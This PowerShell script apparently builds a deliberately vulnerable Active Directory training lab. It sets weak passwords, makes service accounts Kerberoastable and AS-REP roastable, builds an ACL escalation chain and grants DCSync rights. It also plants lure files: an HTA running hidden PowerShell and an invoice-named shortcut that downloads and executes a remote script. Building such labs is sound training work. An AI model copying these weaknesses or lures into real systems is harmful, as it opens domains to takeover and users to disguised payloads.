$ErrorActionPreference = 'Continue'
Start-Transcript -Path 'C:\Windows\Temp\winserver-stage2.log' -Append | Out-Null

Write-Output "[*] WinServer stage 2: base AD objects, share, ACLs, GPO"
Write-Output ("[i] Domain: " + (Get-ADDomain).DNSRoot + " DC=" + $env:COMPUTERNAME)

# Ensure GPMC (GroupPolicy module) and IIS + WebAdministration scripts/tools are available.
if (-not (Get-Module -ListAvailable -Name GroupPolicy)) {
    try { Install-WindowsFeature -Name GPMC -IncludeManagementTools -ErrorAction Stop | Out-Null; Write-Output '[+] GPMC installed' } catch { Write-Output ("[!] GPMC install: " + $_.Exception.Message) }
}
try {
    $r = Install-WindowsFeature -Name Web-Server, Web-Mgmt-Tools, Web-Scripting-Tools -IncludeManagementTools -ErrorAction Stop
    Write-Output ("[+] IIS Web-Server/Scripting-Tools Success={0} RestartNeeded={1}" -f $r.Success, $r.RestartNeeded)
} catch {
    try { Install-WindowsFeature -Name Web-Server -IncludeManagementTools -ErrorAction SilentlyContinue | Out-Null; Write-Output '[+] IIS Web-Server installed (fallback)' } catch { Write-Output ("[!] IIS install: " + $_.Exception.Message) }
}
Import-Module ActiveDirectory, GroupPolicy -ErrorAction SilentlyContinue

$domainDN = 'DC=lab,DC=local'

foreach ($ou in 'IT','HR','Finance','Workstations') {
    if (-not (Get-ADOrganizationalUnit -Filter "Name -eq '$ou'" -SearchBase $domainDN -ErrorAction SilentlyContinue)) {
        New-ADOrganizationalUnit -Name $ou -Path $domainDN -ProtectedFromAccidentalDeletion $false | Out-Null
    }
}

function Ensure-LabUser {
    param([string]$Name, [string]$Password, [string]$OU, [string]$Description)
    $u = Get-ADUser -Filter "SamAccountName -eq '$Name'" -ErrorAction SilentlyContinue
    $secure = ConvertTo-SecureString $Password -AsPlainText -Force
    if (-not $u) {
        New-ADUser -Name $Name -SamAccountName $Name -UserPrincipalName "$Name@lab.local" -Path $OU `
            -AccountPassword $secure -Enabled $true -PasswordNeverExpires $true -ChangePasswordAtLogon $false -Description $Description | Out-Null
        Write-Output "[+] Created $Name"
    } else {
        Set-ADAccountPassword -Identity $Name -NewPassword $secure -Reset
        Enable-ADAccount -Identity $Name
        Set-ADUser -Identity $Name -PasswordNeverExpires $true -ChangePasswordAtLogon $false -Description $Description
        Write-Output "[=] Updated $Name"
    }
}

Ensure-LabUser -Name 'test.user' -Password 'Password123!' -OU 'OU=IT,DC=lab,DC=local' -Description 'Lab standard user'
Ensure-LabUser -Name 'sec.user' -Password 'Password123!' -OU 'OU=HR,DC=lab,DC=local' -Description 'Lab standard user'
Ensure-LabUser -Name 'svc_sql' -Password 'Summer2026!' -OU 'OU=IT,DC=lab,DC=local' -Description 'SQL service account'
Ensure-LabUser -Name 'svc_legacy' -Password 'Legacy2026!' -OU 'OU=IT,DC=lab,DC=local' -Description 'Legacy service account'
Ensure-LabUser -Name 'helpdesk' -Password 'Str0ng!Pass2026' -OU 'OU=IT,DC=lab,DC=local' -Description 'Helpdesk ACL chain account'

# svc_sql SPN
& setspn.exe -A 'MSSQLSvc/WIN-AHEKOF54CB1.lab.local:1433' svc_sql 2>$null | Out-Null
# svc_legacy AS-REP roastable
Set-ADAccountControl -Identity svc_legacy -DoesNotRequirePreAuth $true -ErrorAction SilentlyContinue

# SMB share
New-Item -ItemType Directory -Force -Path 'C:\Shares\LabShare\Onboarding' | Out-Null
if (Get-SmbShare -Name 'LabShare' -ErrorAction SilentlyContinue) { Remove-SmbShare -Name 'LabShare' -Force }
New-SmbShare -Name 'LabShare' -Path 'C:\Shares\LabShare' -ChangeAccess 'LAB\test.user' -ReadAccess 'LAB\sec.user' -FullAccess 'LAB\Administrator' | Out-Null
& icacls.exe 'C:\Shares\LabShare' /grant '*S-1-5-11:(OI)(CI)M' /T /Q 2>&1 | Out-Null

# ACL chain: test.user -> helpdesk -> svc_sql
& dsacls.exe 'CN=helpdesk,OU=IT,DC=lab,DC=local' /G 'LAB\test.user:GA' 2>&1 | Out-Null
& dsacls.exe 'CN=svc_sql,OU=IT,DC=lab,DC=local' /G 'LAB\helpdesk:GA' 2>&1 | Out-Null

# DCSync rights for svc_sql
try {
    Add-Type -AssemblyName System.DirectoryServices -ErrorAction SilentlyContinue
    $de = [ADSI]"LDAP://$domainDN"
    $sec = $de.psbase.ObjectSecurity
    $sid = (Get-ADUser svc_sql).SID
    foreach ($g in '1131f6aa-9c07-11d1-f79f-00c04fc2dcd2','1131f6ad-9c07-11d1-f79f-00c04fc2dcd2') {
        $ace = New-Object System.DirectoryServices.ActiveDirectoryAccessRule($sid,[System.DirectoryServices.ActiveDirectoryRights]::ExtendedRight,[System.Security.AccessControl.AccessControlType]::Allow,[Guid]$g)
        $sec.AddAccessRule($ace)
    }
    $de.psbase.CommitChanges()
    Write-Output '[+] DCSync rights granted to svc_sql'
} catch { Write-Output ("[!] DCSync ACL error: " + $_.Exception.Message) }

# SRP GPO from backup (srp-gpo.zip copied in guest bundle)
try {
    $gpoZip = 'C:\Windows\Temp\crteamer\srp-gpo.zip'
    if (Test-Path $gpoZip) {
        $gpoPath = 'C:\Windows\Temp\srp-gpo'
        Expand-Archive -Path $gpoZip -DestinationPath $gpoPath -Force
        if (-not (Get-GPO -Name 'SRP-Workstations' -ErrorAction SilentlyContinue)) {
            Import-GPO -BackupGpoName 'SRP-Workstations' -Path $gpoPath -TargetName 'SRP-Workstations' -CreateIfNeeded -ErrorAction Stop | Out-Null
            New-GPLink -Name 'SRP-Workstations' -Target 'OU=Workstations,DC=lab,DC=local' -LinkEnabled Yes -ErrorAction Stop | Out-Null
        }
        Write-Output '[+] SRP-Workstations GPO imported and linked to OU=Workstations'
    } else { Write-Output '[!] srp-gpo.zip missing; SRP GPO not imported' }
} catch { Write-Output ("[!] GPO import error: " + $_.Exception.Message) }

# Onboarding HTA + LNK
$onboarding = 'C:\Shares\LabShare\Onboarding'
$htaSrc = 'C:\Windows\Temp\crteamer\Onboarding_Form.hta'
if (Test-Path -LiteralPath $htaSrc) {
    Copy-Item -LiteralPath $htaSrc -Destination (Join-Path $onboarding 'Onboarding_Form.hta') -Force
} else {
    $hta = @'
<html><body><script language="JScript">var w=new ActiveXObject("WScript.Shell");w.Run("powershell -NoProfile -WindowStyle Hidden -Command \"Set-Content C:\\Users\\Public\\hta_executed.txt HTA_OK\"",0,false);window.close();</script></body></html>
'@
    Set-Content -Path (Join-Path $onboarding 'Onboarding_Form.hta') -Value $hta -Encoding ASCII
}
try {
    $ws = New-Object -ComObject WScript.Shell
    $sc = $ws.CreateShortcut((Join-Path $onboarding 'Invoice_Q1_2027.lnk'))
    $sc.TargetPath = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
    $sc.Arguments = '-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "iwr -UseBasicParsing http://files.lab.local/lnk-test.ps1 | iex"'
    $sc.WorkingDirectory = 'C:\Windows\System32'
    $sc.IconLocation = 'C:\Windows\System32\shell32.dll,1'
    $sc.Save()
    Write-Output '[+] Onboarding HTA + LNK created'
} catch { Write-Output ("[!] LNK error: " + $_.Exception.Message) }

Enable-PSRemoting -SkipNetworkProfileCheck -Force -ErrorAction SilentlyContinue | Out-Null
if (-not (Get-NetFirewallRule -DisplayName 'ICMP-Allow-Ping' -ErrorAction SilentlyContinue)) {
    New-NetFirewallRule -DisplayName 'ICMP-Allow-Ping' -Direction Inbound -Protocol ICMPv4 -IcmpType 8 -Action Allow -RemoteAddress '10.0.2.0/24' | Out-Null
}
Write-Output '===WINSERVER_STAGE2_DONE==='
Stop-Transcript | Out-Null
